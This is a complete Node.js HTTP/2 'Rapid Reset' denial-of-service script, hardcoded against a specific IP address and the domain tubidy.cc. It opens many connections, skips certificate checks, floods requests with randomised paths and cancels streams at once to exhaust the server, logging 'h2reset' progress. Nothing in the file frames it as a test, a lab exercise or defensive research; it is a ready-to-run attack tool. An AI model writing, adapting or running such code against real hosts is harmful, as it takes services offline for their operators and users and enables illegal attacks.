import http2 from 'node:http2';
const host = process.argv[2] || '51.222.249.133';
const nconn = Number(process.argv[3] || 50);
const dur = Number(process.argv[4] || 45);
const end = Date.now() + dur * 1000;
let sent = 0, errs = 0, resets = 0;
function start() {
  if (Date.now() > end) return;
  const c = http2.connect('https://' + host + ':443', { rejectUnauthorized: false, servername: 'tubidy.cc', settings: { enablePush: false } });
  c.on('error', () => { errs++; if (Date.now() < end) setTimeout(start, 30); });
  c.on('goaway', () => { try { c.close(); } catch (e) {} });
  c.on('connect', () => {
    const loop = () => {
      if (Date.now() > end) { try { c.close(); } catch (e) {} return; }
      for (let i = 0; i < 12; i++) {
        try {
          const r = c.request({ ':method': 'GET', ':path': '/?rr=' + Math.random().toString(36).slice(2), ':scheme': 'https', ':authority': 'tubidy.cc' });
          r.on('error', () => {}); r.on('response', () => { try { r.close(http2.constants.NGHTTP2_CANCEL); resets++; } catch (e) {} });
          r.end(); sent++;
          if ((i & 1) === 0) { try { r.close(http2.constants.NGHTTP2_CANCEL); resets++; } catch (e) {} }
        } catch (e) { errs++; }
      }
      setImmediate(loop);
    };
    loop();
  });
  setTimeout(() => { try { c.destroy(); } catch (e) {} }, dur * 1000 + 1500);
}
for (let i = 0; i < nconn; i++) start();

setInterval(() => { console.log('h2reset progress sent=' + (typeof sent!=='undefined'?sent:0) + ' resets=' + (typeof resets!=='undefined'?resets:0) + ' frames=' + (typeof frames!=='undefined'?frames:0) + ' conns=' + (typeof conns!=='undefined'?conns:0)); }, 4000);
setTimeout(() => { console.log('h2reset sent=' + sent + ' resets=' + resets + ' errs=' + errs); process.exit(0); }, dur * 1000 + 800);
